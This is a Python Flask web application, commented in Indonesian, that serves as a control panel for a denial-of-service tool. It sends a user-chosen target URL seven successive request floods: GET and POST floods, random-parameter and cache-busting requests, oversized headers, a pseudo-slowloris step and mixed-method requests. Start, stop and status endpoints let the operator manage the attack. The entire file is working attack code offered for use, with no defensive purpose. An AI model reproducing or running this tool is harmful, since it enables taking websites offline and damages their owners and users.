from flask import Flask, render_template, request, jsonify
import threading
import requests
import random
import time

sakhaOS = Flask(__name__)

attack_status = {
    "running": False,
    "target": "",
    "layer": 0,
    "total": 0,
    "success": 0,
    "failed": 0
}

# LAYER 1 - HTTP FLOOD
def layer1_http_flood(url, jumlah, thread):
    for i in range(jumlah):
        try:
            requests.get(url, headers={"User-Agent": "Mozilla/5.0"}, timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 2 - POST FLOOD
def layer2_post_flood(url, jumlah, thread):
    for i in range(jumlah):
        try:
            requests.post(url, data={"x": "x"*1024}, timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 3 - RANDOM PARAM
def layer3_random_param(url, jumlah, thread):
    for i in range(jumlah):
        try:
            rand = random.randint(1, 999999)
            requests.get(f"{url}?id={rand}", timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 4 - CACHE BUSTER
def layer4_cache_buster(url, jumlah, thread):
    for i in range(jumlah):
        try:
            requests.get(f"{url}?_={time.time()}", timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 5 - LARGE HEADER
def layer5_large_header(url, jumlah, thread):
    headers = {
        "User-Agent": "Mozilla/5.0",
        "X-Custom": "x"*2048,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
    }
    for i in range(jumlah):
        try:
            requests.get(url, headers=headers, timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 6 - SLOWLORIS
def layer6_slowloris(url, jumlah, thread):
    for i in range(jumlah):
        try:
            s = requests.Session()
            s.get(url, timeout=2)
            time.sleep(5)
            s.get(url, timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

# LAYER 7 - MULTI METHOD
def layer7_multi_method(url, jumlah, thread):
    methods = ["GET", "POST", "HEAD", "OPTIONS"]
    for i in range(jumlah):
        try:
            method = random.choice(methods)
            if method == "GET":
                requests.get(url, timeout=2)
            elif method == "POST":
                requests.post(url, data={"x": "x"}, timeout=2)
            else:
                requests.options(url, timeout=2)
            attack_status["success"] += 1
        except:
            attack_status["failed"] += 1

layers = [
    ("HTTP Flood", layer1_http_flood),
    ("POST Flood", layer2_post_flood),
    ("Random Param", layer3_random_param),
    ("Cache Buster", layer4_cache_buster),
    ("Large Header", layer5_large_header),
    ("Slowloris", layer6_slowloris),
    ("Multi Method", layer7_multi_method)
]

def run_attack(target, jumlah, thread):
    attack_status["running"] = True
    attack_status["target"] = target
    attack_status["total"] = 0
    attack_status["success"] = 0
    attack_status["failed"] = 0

    for idx, (name, func) in enumerate(layers, 1):
        if not attack_status["running"]:
            break
        attack_status["layer"] = idx
        attack_status["total"] += jumlah
        print(f"[*] Layer {idx} — {name} menyerang {target}")
        func(target, jumlah, thread)
        time.sleep(0.5)

    attack_status["running"] = False
    print("[+] Serangan selesai, kontol!")

@sakhaOS.route('/')
def index():
    return render_template('index.html')

@sakhaOS.route('/start', methods=['POST'])
def start():
    data = request.json
    target = data.get('target')
    jumlah = int(data.get('jumlah', 1000))
    thread = int(data.get('thread', 100))

    if thread > 100:
        return jsonify({"status": "error", "message": "Thread maksimal 100!"})

    if attack_status["running"]:
        return jsonify({"status": "error", "message": "Serangan sedang berjalan!"})

    threading.Thread(target=run_attack, args=(target, jumlah, thread)).start()
    return jsonify({"status": "success", "message": "Serangan dimulai!"})

@sakhaOS.route('/stop', methods=['POST'])
def stop():
    attack_status["running"] = False
    return jsonify({"status": "success", "message": "Serangan dihentikan!"})

@sakhaOS.route('/status')
def status():
    return jsonify(attack_status)

if __name__ == '__main__':
    sakhaOS.run(host='0.0.0.0', port=5000, debug=True)
